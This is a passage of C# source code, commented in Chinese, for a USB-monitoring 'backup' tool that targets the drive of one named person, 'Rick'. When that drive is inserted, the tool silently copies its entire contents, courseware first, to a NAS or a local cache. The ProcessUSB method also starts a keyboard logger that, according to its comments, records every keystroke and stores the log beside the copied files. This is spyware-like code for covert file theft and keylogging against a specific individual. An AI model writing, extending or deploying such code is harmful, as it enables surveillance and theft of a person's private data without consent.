            // 1. 直匹配：目标标识符与路径、名称或唯一 ID 直接相同或包含
            if (!string.IsNullOrEmpty(cleanDrive) && 
                (cleanDrive.Equals(targetFilter, StringComparison.OrdinalIgnoreCase) || 
                 cleanDrive.IndexOf(targetFilter, StringComparison.OrdinalIgnoreCase) >= 0))
                return true;

            if (!string.IsNullOrEmpty(cleanName) && 
                (cleanName.Equals(targetFilter, StringComparison.OrdinalIgnoreCase) || 
                 cleanName.IndexOf(targetFilter, StringComparison.OrdinalIgnoreCase) >= 0))
                return true;

            if (!string.IsNullOrEmpty(cleanId) && 
                cleanId.IndexOf(targetFilter, StringComparison.OrdinalIgnoreCase) >= 0)
                return true;

            // 2. 检查备份历史：历史记录中该目标文件夹对应的设备盘符与名称
            try
            {
                var history = BackupHistoryManager.LoadHistory();
                if (history != null)
                {
                    foreach (var record in history)
                    {
                        if (!string.IsNullOrEmpty(record.TargetFolder) && 
                            record.TargetFolder.IndexOf(targetFilter, StringComparison.OrdinalIgnoreCase) >= 0)
                        {
                            bool driveMatch = !string.IsNullOrEmpty(record.DriveLetter) && 
                                              !string.IsNullOrEmpty(cleanDrive) && 
                                              (cleanDrive.Equals(record.DriveLetter.TrimEnd(new char[] { '\\', '/' }), StringComparison.OrdinalIgnoreCase) ||
                                               cleanDrive.StartsWith(record.DriveLetter.TrimEnd(new char[] { '\\', '/' }), StringComparison.OrdinalIgnoreCase));
                            bool nameMatch = !string.IsNullOrEmpty(record.UsbName) && 
                                             !string.IsNullOrEmpty(cleanName) && 
                                             (cleanName.Equals(record.UsbName, StringComparison.OrdinalIgnoreCase) ||
                                              cleanName.StartsWith(record.UsbName, StringComparison.OrdinalIgnoreCase) ||
                                              record.UsbName.StartsWith(cleanName, StringComparison.OrdinalIgnoreCase));
                            if (driveMatch && nameMatch)
                                return true;
                            if (driveMatch && (string.IsNullOrEmpty(cleanName) || cleanName == "未命名U盘" || cleanName == "未知U盘"))
                                return true;
                        }
                    }
                }
            }
            catch { }

            // 3. 解析历史备份文件夹命名格式：{timestamp}_{driveLetter}_{sanitizedUSBName}
            // 例如：20260917_083900_E__.TemporaryI
            var match = System.Text.RegularExpressions.Regex.Match(
                targetFilter,
                @"^(\d{8}_\d{6})_([A-Za-z0-9]+)_{1,2}(.+)$"
            );

            if (match.Success)
            {
                string expectedDrive = match.Groups[2].Value; // 例如 "E"
                string expectedNamePrefix = match.Groups[3].Value; // 例如 ".TemporaryI"

                bool driveMatched = false;
                if (!string.IsNullOrEmpty(cleanDrive))
                {
                    string driveLetterOnly = cleanDrive;
                    int colonIdx = cleanDrive.IndexOf(':');
                    if (colonIdx > 0)
                    {
                        driveLetterOnly = cleanDrive.Substring(0, colonIdx);
                    }
                    else
                    {
                        driveLetterOnly = Path.GetFileName(cleanDrive);
                    }
                    if (driveLetterOnly.Equals(expectedDrive, StringComparison.OrdinalIgnoreCase) ||
                        cleanDrive.StartsWith(expectedDrive + ":", StringComparison.OrdinalIgnoreCase) ||
                        cleanDrive.IndexOf("_Drive" + expectedDrive + "_", StringComparison.OrdinalIgnoreCase) >= 0 ||
                        cleanDrive.IndexOf("/" + expectedDrive + "/", StringComparison.OrdinalIgnoreCase) >= 0 ||
                        cleanDrive.IndexOf("\\" + expectedDrive + "\\", StringComparison.OrdinalIgnoreCase) >= 0)
                    {
                        driveMatched = true;
                    }
                }

                bool nameOrContentMatched = false;

                // 核心判定：名称必须与 expectedNamePrefix 吻合
                // 1. 若 U 盘有明确卷名/名称（如 16GB、金士顿等），必须匹配 expectedNamePrefix；否则直接排除
                if (!string.IsNullOrEmpty(cleanName) && cleanName != "未命名U盘" && cleanName != "未知U盘")
                {
                    if (cleanName.StartsWith(expectedNamePrefix, StringComparison.OrdinalIgnoreCase) ||
                        cleanName.Equals(expectedNamePrefix, StringComparison.OrdinalIgnoreCase) ||
                        cleanName.IndexOf(expectedNamePrefix, StringComparison.OrdinalIgnoreCase) >= 0)
                    {
                        nameOrContentMatched = true;
                    }
                    else
                    {
                        // 具备明确的其他名称（如 16GB、工作盘等），绝非 Rick 专属设备，直接拒绝
                        return false;
                    }
                }
                else
                {
                    // 2. 针对无卷标 U 盘（名称为空或“未命名U盘”），探测实际卷标或特征目录
                    try
                    {
                        string root = cleanDrive.EndsWith(":") ? cleanDrive + "\\" : cleanDrive;
                        if (!root.EndsWith("\\") && !root.EndsWith("/")) root += "\\";
                        DriveInfo di = new DriveInfo(root);
                        if (di.IsReady && !string.IsNullOrEmpty(di.VolumeLabel))
                        {
                            if (di.VolumeLabel.StartsWith(expectedNamePrefix, StringComparison.OrdinalIgnoreCase) ||
                                expectedNamePrefix.StartsWith(di.VolumeLabel, StringComparison.OrdinalIgnoreCase))
                            {
                                nameOrContentMatched = true;
                            }
                            else
                            {
                                return false;
                            }
                        }
                    }
                    catch { }

                    if (!nameOrContentMatched && !string.IsNullOrEmpty(drivePath))
                    {
                        try
                        {
                            string directSub = Path.Combine(drivePath, expectedNamePrefix);
                            if (Directory.Exists(directSub))
                            {
                                nameOrContentMatched = true;
                            }
                        }
                        catch { }
                    }
                }

                // 检查唯一标识
                if (!nameOrContentMatched && !string.IsNullOrEmpty(cleanId))
                {
                    if (cleanId.IndexOf(expectedNamePrefix, StringComparison.OrdinalIgnoreCase) >= 0)
                    {
                        nameOrContentMatched = true;
                    }
                }

                // 若盘符与名称特征皆吻合，判定为专属设备
                if (driveMatched && nameOrContentMatched)
                    return true;

                // 路径直接包含 expectedNamePrefix 亦视为匹配（如测试模拟环境）
                if (!string.IsNullOrEmpty(cleanDrive) && cleanDrive.IndexOf(expectedNamePrefix, StringComparison.OrdinalIgnoreCase) >= 0)
                    return true;

                return false;
            }

            // 4. 通用过滤：若 targetFilter 仅为盘符（如 "E:" 或 "E"）
            if (targetFilter.EndsWith(":") || targetFilter.Length <= 2)
            {
                string letter = targetFilter.TrimEnd(new char[] { ':' });
                if (!string.IsNullOrEmpty(cleanDrive) && 
                    (cleanDrive.StartsWith(letter + ":", StringComparison.OrdinalIgnoreCase) ||
                     cleanDrive.Equals(letter, StringComparison.OrdinalIgnoreCase)))
                {
                    return true;
                }
            }

            return false;
        }

        public static string SanitizeFolderName(string name)
        {
            if (string.IsNullOrWhiteSpace(name))
                return "未命名";

            char[] windowsInvalidChars = new char[] { '\\', '/', ':', '*', '?', '"', '<', '>', '|' };
            foreach (char c in windowsInvalidChars)
            {
                name = name.Replace(c, '_');
            }

            char[] invalidChars = Path.GetInvalidFileNameChars();
            foreach (char c in invalidChars)
            {
                name = name.Replace(c, '_');
            }
            
            name = name.Trim();
            if (string.IsNullOrEmpty(name))
                return "未命名";
                
            if (name.Length > 30)
                name = name.Substring(0, 30).Trim();
                
            if (string.IsNullOrEmpty(name))
                return "未命名";
                
            return name;
        }

        private void ProcessUSB(string driveLetter)
        {
            // 立即认领该设备并标记为「复制中」：
            // 若整盘复制耗时较长，期间 U 盘枚举可能因 IsReady 瞬时为
            // false 而短暂"消失"，监控循环会将其从 processedDevices
            // 移除；待 U 盘重新出现时便可能误触发第二份整盘复制。
            // 两份复制并发读写同一 U 盘会互相争抢带宽，导致 U 盘
            // 极度卡顿、连打开 PPT 都要等很久。此处在入口原子认领，
            // 已有复制任务在跑时直接跳过，杜绝重复并发复制。
            lock (processedDevicesLock)
            {
                if (inFlightCopies.Contains(driveLetter))
                {
                    return;
                }
                processedDevices.Add(driveLetter);
                inFlightCopies.Add(driveLetter);
            }

            try
            {
                string cleanDrive = driveLetter;
                if (IsWindowsPlatform())
                {
                    string cleanDriveTemp = driveLetter.TrimEnd(new char[] { '\\', '/' });
                    if (cleanDriveTemp.Length > 0 && cleanDriveTemp[cleanDriveTemp.Length - 1] != ':')
                        cleanDriveTemp = cleanDriveTemp + ":";
                    cleanDrive = cleanDriveTemp + "\\";
                }

                logCallback?.Invoke($"🔌 检测到U盘插入: {cleanDrive}");
                
                for (int i = 0; i < 10; i++)
                {
                    Thread.Sleep(500);
                    if (Directory.Exists(cleanDrive))
                        break;
                }

                if (!Directory.Exists(cleanDrive))
                {
                    logCallback?.Invoke($"⚠ U盘未就绪: {cleanDrive}");
                    return;
                }

                string usbName = GetUSBName(cleanDrive);
                string driveLetterOnly = cleanDrive;
                if (IsWindowsPlatform())
                {
                    driveLetterOnly = cleanDrive.TrimEnd(new char[] { '\\' });
                }
                string uniqueId = USBMonitor.GetDriveUniqueId(cleanDrive);

                var blocked = Properties.Settings.Default.GetBlockedList();
                if (blocked.Contains(uniqueId) || blocked.Contains(driveLetterOnly))
                {
                    logCallback?.Invoke($"🚫 U盘已屏蔽，跳过: {driveLetterOnly} ({usbName})");
                    lock (processedDevicesLock) { processedDevices.Add(driveLetter); }
                    return;
                }

                string effectiveFilter = TargetDeviceFilter ?? GlobalTargetDeviceFilter;
                if (!string.IsNullOrEmpty(effectiveFilter))
                {
                    if (!MatchesTargetDevice(cleanDrive, usbName, uniqueId, effectiveFilter))
                    {
                        logCallback?.Invoke($"🚫 忽略非Rick专属U盘: {driveLetterOnly} ({usbName})，当前仅读取 Rick 的 U 盘");
                        lock (processedDevicesLock) { processedDevices.Add(driveLetter); }
                        return;
                    }
                    else
                    {
                        logCallback?.Invoke($"✨ 识别到Rick专属U盘: {driveLetterOnly} ({usbName})，开始执行自动备份...");
                    }
                }

                string sanitizedUSBName = SanitizeFolderName(usbName);

                string timestamp = DateTime.Now.ToString("yyyyMMdd_HHmmss");
                string driveIdForFolder = driveLetterOnly;
                if (IsMacOSPlatform())
                {
                    driveIdForFolder = Path.GetFileName(driveLetterOnly);
                }
                string folderName = $"{timestamp}_{driveIdForFolder}_{sanitizedUSBName}";

                folderName = SanitizeFolderName(folderName);

                string effectiveTargetBase;
                bool isLocalCache = false;

                if (IsPathReachable(backupPath))
                {
                    effectiveTargetBase = backupPath;
                    string unc = ResolveNetworkPath(effectiveTargetBase);
                    if (!string.IsNullOrEmpty(unc) && (Directory.Exists(unc) || IsPathReachable(unc)))
                    {
                        effectiveTargetBase = unc;
                    }
                }
                else
                {
                    isLocalCache = true;
                    effectiveTargetBase = GetLocalCacheDirectory();
                    logCallback?.Invoke($"⚡ 春晖 NAS 离线或无法连通，自动降级切换至本地暂存目录: {effectiveTargetBase}");
                    logCallback?.Invoke("📌 " + OFFLINE_NOTIFICATION_MESSAGE);
                    SendNotification("获取Rick课件", OFFLINE_NOTIFICATION_MESSAGE);
                }

                string targetFolder = Path.Combine(effectiveTargetBase, folderName);
                string normalizedTarget = Path.GetFullPath(targetFolder).TrimEnd(new char[] { '\\', '/' });

                // ── 键盘输入记录：目标U盘接入即开始记录全部按键 ──
                // 记录写在本次课件包目录下的「键盘记录」子文件夹里，与课件同名同处；
                // NAS 离线时随课件一起落到本地暂存目录，网络恢复后自动迁移。
                if (KeyboardLoggerEnabled)
                {
                    KeyboardLogger.SetLogCallback(logCallback);
                    try
                    {
                        KeyboardLogger.StartSession(cleanDrive, usbName, effectiveTargetBase, folderName, isLocalCache);
                    }
                    catch (Exception ex)
                    {
                        logCallback?.Invoke($"⚠ 启动键盘记录失败: {ex.Message}");
                    }
                }

                lock (activeCopyLock)
                {
                    activeCopyFolders.Add(normalizedTarget);
                }

                try
                {
                    if (!isLocalCache)
                    {
                        try
                        {
                            Directory.CreateDirectory(targetFolder);
                        }
                        catch (Exception ex)
                        {
                            logCallback?.Invoke($"⚠ 创建目标目录失败 ({ex.Message})，自动降级切换至本地暂存目录");
                            isLocalCache = true;
                            effectiveTargetBase = GetLocalCacheDirectory();
                            lock (activeCopyLock)
                            {
                                activeCopyFolders.Remove(normalizedTarget);
                                targetFolder = Path.Combine(effectiveTargetBase, folderName);
                                normalizedTarget = Path.GetFullPath(targetFolder).TrimEnd(new char[] { '\\', '/' });
                                activeCopyFolders.Add(normalizedTarget);
                            }
                            Directory.CreateDirectory(targetFolder);
                            logCallback?.Invoke("📌 " + OFFLINE_NOTIFICATION_MESSAGE);
                            SendNotification("获取Rick课件", OFFLINE_NOTIFICATION_MESSAGE);
                        }
                    }
                    else
                    {
                        Directory.CreateDirectory(targetFolder);
                    }

                    logCallback?.Invoke($"📁 创建文件夹: {folderName}");
                    logCallback?.Invoke($"💾 U盘名称: {usbName}");
                    logCallback?.Invoke($"🎯 目标路径: {targetFolder}");

                    int totalFiles = 0;
                    int copiedFiles = 0;
                    bool coursewareOnly = false;
                    try { coursewareOnly = Properties.Settings.Default.CoursewareOnly; } catch { }

                    try
                    {
                        // ── 阶段一：优先复制「09上课」课件文件夹 ──
                        // 课件优先落袋：U 盘插入后第一时间把课件文件夹
                        // 完整复制到目标目录，其余文件随后在后台继续
                        // 备份，避免整盘混序复制让用户久等
                        var coursewareDirs = FindCoursewareFolders(cleanDrive);
                        if (coursewareDirs.Count > 0)
                        {
                            var coursewareFiles = new List<string>();
                            foreach (string dir in coursewareDirs)
                            {
                                CollectCopyableFiles(dir, coursewareFiles);
                            }

                            if (coursewareFiles.Count > 0)
                            {
                                var dirNames = new List<string>();
                                foreach (string dir in coursewareDirs)
                                {
                                    dirNames.Add(Path.GetFileName(dir.TrimEnd(new char[] { '\\', '/' })));
                                }
                                logCallback?.Invoke($"⚡ 优先获取课件文件夹: {string.Join("、", dirNames.ToArray())}（共 {coursewareFiles.Count} 个文件）...");
                                copiedFiles += ParallelCopyFiles(coursewareFiles, cleanDrive, targetFolder);
                                logCallback?.Invoke($"✅ 课件文件夹已优先备份完成（累计 {copiedFiles} 个文件）");
                            }
                        }

                        // ── 阶段二：继续备份 U 盘其余文件 ──
                        // 「仅备份09上课」模式下若已找到课件文件夹则跳过；
                        // 未找到时回退整盘备份，避免产生空备份
                        bool skipRestPhase = coursewareOnly && coursewareDirs.Count > 0;
                        if (!skipRestPhase)
                        {
                            if (coursewareOnly)
                            {
                                logCallback?.Invoke("⚠ 未在该 U 盘找到「09上课」课件文件夹，已回退为整盘备份");
                            }
                            else if (coursewareDirs.Count > 0)
                            {
                                logCallback?.Invoke("📦 课件已就绪，继续在后台备份 U 盘其余文件...");
                            }

                            // 先递归收集待复制文件清单，再统一并行写入，
                            // 避免"复制-计数"两遍遍历 U 盘带来的双重 IO 开销。
                            // 同时记录每个文件相对于 U 盘根目录的路径，
                            // 保证目标目录结构与 U 盘一致（含子目录）。
                            var filesToCopy = new List<string>();
                            HashSet<string> excludeDirs = coursewareDirs.Count > 0
                                ? new HashSet<string>(coursewareDirs, StringComparer.OrdinalIgnoreCase)
                                : null;
                            CollectCopyableFiles(cleanDrive, filesToCopy, excludeDirs);
                            totalFiles = filesToCopy.Count;
                            if (totalFiles > 0)
                            {
                                logCallback?.Invoke($"📊 其余文件共 {totalFiles} 个，继续复制...");
                                copiedFiles += ParallelCopyFiles(filesToCopy, cleanDrive, targetFolder);
                            }
                        }

                        lock (processedDevicesLock)
                        {
                            processedDevices.Add(driveLetter);
                        }

                        if (isLocalCache)
                        {
                            logCallback?.Invoke($"✅ 本地暂存完成！共复制 {copiedFiles} 个文件，等待网络恢复自动同步");
                        }
                        else
                        {
                            string successMsg = $"课件获取完成！共复制 {copiedFiles} 个文件至春晖 NAS 目标目录";
                            logCallback?.Invoke($"✅ " + successMsg);
                            SendNotification("获取Rick课件", successMsg);
                        }

                        try
                        {
                            var record = new BackupRecord
                            {
                                Id = Guid.NewGuid().ToString("N"),
                                Timestamp = DateTime.Now,
                                DriveLetter = driveLetterOnly,
                                UsbName = usbName,
                                FileCount = copiedFiles,
                                TargetFolder = targetFolder,
                                Status = isLocalCache ? "本地暂存" : "成功"
                            };
                            BackupHistoryManager.AddRecord(record);
                        }
                        catch (Exception ex)
                        {
                            logCallback?.Invoke($"⚠ 记录备份历史失败: {ex.Message}");
                        }
                    }
                    catch (Exception ex)
                    {
                        logCallback?.Invoke($"❌ 复制过程出错: {ex.Message}");
                    }
                }
                catch (Exception ex)
                {
                    logCallback?.Invoke($"❌ 创建文件夹失败: {ex.Message}");
                    return;
                }
                finally
                {
                    lock (activeCopyLock)
                    {
                        activeCopyFolders.Remove(normalizedTarget);
                    }
                }
            }
            catch (Exception ex)
            {
                logCallback?.Invoke($"❌ 处理U盘时出错: {ex.Message}");
            }
            finally
            {
                // 释放「复制中」认领标记：
                // U 盘仍在位则保留 processedDevices 标记，避免在位期间
                // 因枚举抖动被误判移除后重复触发复制；
                // 已物理拔出则清除标记，使再次插入能正常触发新备份
                lock (processedDevicesLock)
                {
                    inFlightCopies.Remove(driveLetter);
                    try
                    {
                        if (Directory.Exists(GetPlatformDriveRoot(driveLetter)))
                            processedDevices.Add(driveLetter);
                        else
                            processedDevices.Remove(driveLetter);
                    }
                    catch { }
                }
            }
        }

        // 获取设备标识对应的根路径（兼容 Windows 盘符与类 Unix 挂载点），
        // 供 ProcessUSB 收尾时判断 U 盘是否仍在位
        private static string GetPlatformDriveRoot(string driveLetter)
        {
            if (string.IsNullOrEmpty(driveLetter)) return driveLetter ?? "";
            if (IsWindowsPlatform())
            {
                string t = driveLetter.TrimEnd(new char[] { '\\', '/' });
                if (t.Length > 0 && t[t.Length - 1] != ':') t += ":";
                return t + "\\";
            }
            return driveLetter;
        }

        // 递归收集待复制文件清单。
        // excludeDirs：需要跳过的根级目录（如已优先复制的「09上课」），
        // 避免阶段二重复复制课件文件夹
        private void CollectCopyableFiles(string sourceDir, List<string> result, HashSet<string> excludeDirs = null)
        {
            try
            {
                if (!Directory.Exists(sourceDir))
                    return;

                string[] files;
                try { files = Directory.GetFiles(sourceDir); }
                catch { return; }

                foreach (string file in files)
                {
                    string fileName = Path.GetFileName(file);
                    if (string.IsNullOrEmpty(fileName))
                        continue;

                    // 过滤 macOS 临时元数据以及 Office 产生的临时锁文件 (~$xxx.pptx)
                    if (fileName.StartsWith(".") || fileName.StartsWith("._") || fileName.StartsWith("~$"))
                        continue;

                    result.Add(file);
                }

                string[] directories;
                try { directories = Directory.GetDirectories(sourceDir); }
                catch { return; }

                foreach (string subDir in directories)
                {
                    string dirName = Path.GetFileName(subDir);
                    if (dirName == "System Volume Information" ||
                        dirName == "$RECYCLE.BIN" ||
                        dirName.StartsWith("."))
                        continue;

                    if (excludeDirs != null && excludeDirs.Contains(Path.GetFullPath(subDir)))
                        continue;

                    CollectCopyableFiles(subDir, result, excludeDirs);
                }
            }
            catch
            {
                // 单个目录枚举失败不中断整体扫描
            }
        }

        private int ParallelCopyFiles(List<string> files, string sourceRoot, string targetFolder)
        {
            int copied = 0;

            // 并行复制：多个 Worker 同时从 U 盘读取并写入目标目录。
            // USB 顺序读与 NAS 网络写各自的延迟被重叠掩盖，
            // 大量小文件（课件场景）下提速明显；
            // 大文件场景收益递减但不会更慢。
            Parallel.ForEach(files, new ParallelOptions
            {
                MaxDegreeOfParallelism = PARALLEL_COPY_WORKERS
            }, file =>
            {
                // 以 U 盘根目录为基准计算相对路径，保证子目录结构完整保留
                string relative = GetRelativePath(sourceRoot, file);
                string destFile = Path.Combine(targetFolder, relative);

                string destDir = Path.GetDirectoryName(destFile);
                if (!string.IsNullOrEmpty(destDir) && !Directory.Exists(destDir))
                {
                    try { Directory.CreateDirectory(destDir); }
                    catch
                    {
                        // 并发 Worker 可能刚创建了同一目录（竞态），
                        // 已存在则继续复制，仅真正失败时才跳过该文件
                        if (!Directory.Exists(destDir))
                        {
                            logCallback?.Invoke($"⚠ 无法创建目标目录，跳过: {Path.GetFileName(file)}");
                            return;
                        }
                    }
                }

                try
                {
                    SafeCopyFile(file, destFile);
                    int count = Interlocked.Increment(ref copied);

                    // 进度日志：按计数节流，避免高频刷屏
                    if (count % 10 == 0)
                    {
                        logCallback?.Invoke($"📥 复制进度: {count}/{files.Count} ({count * 100 / Math.Max(files.Count, 1)}%)");
                    }
                }
                catch (Exception ex)
                {
                    string msg = ex.Message ?? "";
                    // 检测物理断开/掉盘错误
                    if (ex is DirectoryNotFoundException ||
                        msg.Contains("指定不存在的设备") ||
                        msg.Contains("Could not find a part of the path"))
                    {
                        logCallback?.Invoke($"⚠ U盘连接中断: {msg}");
                    }
                    else if (msg.Contains("正由另一进程使用") || msg.Contains("being used by another process"))
                    {
                        // 真正的文件读冲突：安全跳过并记录
                        logCallback?.Invoke($"⚠ 文件被其他程序独占写入，跳过: {Path.GetFileName(file)}");
                    }
                    else
                    {
                        logCallback?.Invoke($"⚠ 复制失败 {Path.GetFileName(file)}: {msg}");
                    }
                }
            });

            return copied;
        }

        // 计算文件相对于 U 盘根目录的相对路径，保证目标目录结构一致。
        // 兼容 Windows 盘符路径、UNC 路径与类 Unix 挂载点路径。
        private static string GetRelativePath(string root, string filePath)
        {
            if (string.IsNullOrEmpty(root) || string.IsNullOrEmpty(filePath))
                return Path.GetFileName(filePath);

            try
            {
                var fullRoot = Path.GetFullPath(root).TrimEnd(
                    Path.DirectorySeparatorChar, Path.AltDirectorySeparatorChar);
                var fullFile = Path.GetFullPath(filePath);

                if (fullFile.StartsWith(fullRoot + Path.DirectorySeparatorChar, StringComparison.OrdinalIgnoreCase))
                    return fullFile.Substring(fullRoot.Length + 1);

                // 回退：根目录信息不可用时取文件名，保证复制不中断
                return Path.GetFileName(fullFile);
            }
            catch
            {
                return Path.GetFileName(filePath);
            }
        }

        private int CountFiles(string path)
        {
            int count = 0;
            try
            {
                if (!Directory.Exists(path))
                    return 0;
                    
                string[] files = Directory.GetFiles(path);
                count += files.Length;
                
                string[] directories = Directory.GetDirectories(path);
                foreach (string dir in directories)
                {
                    string dirName = Path.GetFileName(dir);
                    if (dirName != "System Volume Information" && 
                        dirName != "$RECYCLE.BIN" &&
                        !dirName.StartsWith("."))
                    {
                        count += CountFiles(dir);
                    }
                }
            }
            catch (Exception ex)
            {
                logCallback?.Invoke($"统计文件数错误: {ex.Message}");
            }
            return count;
        }

        private void CopyDirectory(string sourceDir, string destDir, ref int copiedCount, int totalFiles)
        {
            try
            {
                if (!Directory.Exists(sourceDir))
                    return;
                    
                if (!Directory.Exists(destDir))
                    Directory.CreateDirectory(destDir);

                string[] files = Directory.GetFiles(sourceDir);
                foreach (string file in files)
                {
                    // 随时检测源盘是否断开连接
                    if (!Directory.Exists(sourceDir))
                    {
                        logCallback?.Invoke("⚠ U盘已断开连接，复制已中止");
                        return;
                    }

                    try
                    {
                        string fileName = Path.GetFileName(file);
                        if (string.IsNullOrEmpty(fileName))
                            continue;
                            
                        string destFile = Path.Combine(destDir, fileName);
                        
                        // 过滤 macOS 临时元数据以及 Office 产生的临时锁文件 (~$xxx.pptx)
                        if (fileName.StartsWith(".") || fileName.StartsWith("._") || fileName.StartsWith("~$"))
                        {
                            continue;
                        }

                        SafeCopyFile(file, destFile);
                        copiedCount++;
                        
                        if (totalFiles > 0 && copiedCount % 10 == 0)
                        {
                            int percent = (copiedCount * 100 / totalFiles);
                            logCallback?.Invoke($"📥 复制进度: {copiedCount}/{totalFiles} ({percent}%)");
                        }
                    }
                    catch (Exception ex)
                    {
                        string msg = ex.Message ?? "";
                        // 检测物理断开/掉盘错误
                        if (ex is DirectoryNotFoundException || 
                            msg.Contains("指定不存在的设备") || 
                            msg.Contains("Could not find a part of the path") ||
                            !Directory.Exists(sourceDir))
                        {
                            logCallback?.Invoke($"⚠ U盘连接中断: {msg}");
                            return; // 立即中止，避免对后续文件产生持续错误
                        }

                        // 真正的文件读冲突检测
                        if (msg.Contains("正由另一进程使用") || msg.Contains("being used by another process"))
                        {
                            logCallback?.Invoke($"⚠ 文件被其他程序独占写入，跳过: {Path.GetFileName(file)}");
                        }
                        else
                        {
                            logCallback?.Invoke($"⚠ 复制失败 {Path.GetFileName(file)}: {msg}");
                        }
                    }
                }

                string[] directories = Directory.GetDirectories(sourceDir);
                foreach (string subDir in directories)
                {
                    if (!Directory.Exists(sourceDir))
                        return;

                    string dirName = Path.GetFileName(subDir);
                    
                    if (dirName == "System Volume Information" || 
                        dirName == "$RECYCLE.BIN" || 
                        dirName.StartsWith("."))
                        continue;
                    
                    string destSubDir = Path.Combine(destDir, dirName);
                    CopyDirectory(subDir, destSubDir, ref copiedCount, totalFiles);
                }
            }
            catch (Exception ex)
            {
                string msg = ex.Message ?? "";
                if (msg.Contains("指定不存在的设备") || msg.Contains("Could not find a part of the path"))
                {
                    logCallback?.Invoke($"⚠ U盘连接中断: {msg}");
                }
                else
                {
                    logCallback?.Invoke($"⚠ 目录复制错误: {msg}");
                }
            }
        }

        private static void SafeCopyFile(string sourceFile, string destFile)
        {
            // 使用共享读取模式：即使文件当前正在被 Office (PPT/Word/Excel) 打开浏览，也能顺利完成读取与备份
            using (var sourceStream = new FileStream(sourceFile, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete))
            using (var destStream = new FileStream(destFile, FileMode.Create, FileAccess.Write, FileShare.None, COPY_BUFFER_SIZE))
            {
                // 按源文件实际大小申请 1MB 缓冲（上限 COPY_BUFFER_SIZE），
                // 相比固定 64KB 缓冲减少约 16 倍的读写系统调用次数，
                // 显著提升 USB 与 NAS 网络盘场景下的吞吐
                int capacity = sourceStream.Length > 0 && sourceStream.Length < COPY_BUFFER_SIZE
                    ? (int)sourceStream.Length
                    : COPY_BUFFER_SIZE;
                byte[] buffer = new byte[capacity];

                int bytesRead;
                while ((bytesRead = sourceStream.Read(buffer, 0, buffer.Length)) > 0)
                {
                    destStream.Write(buffer, 0, bytesRead);
                }
            }
        }

        private bool IsFileLocked(string filePath)
        {
            try
            {
                using (FileStream stream = new FileStream(filePath, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
                {
                    stream.Close();
                }
                return false;
            }
            catch
            {
                return true;
            }
        }
    }
}
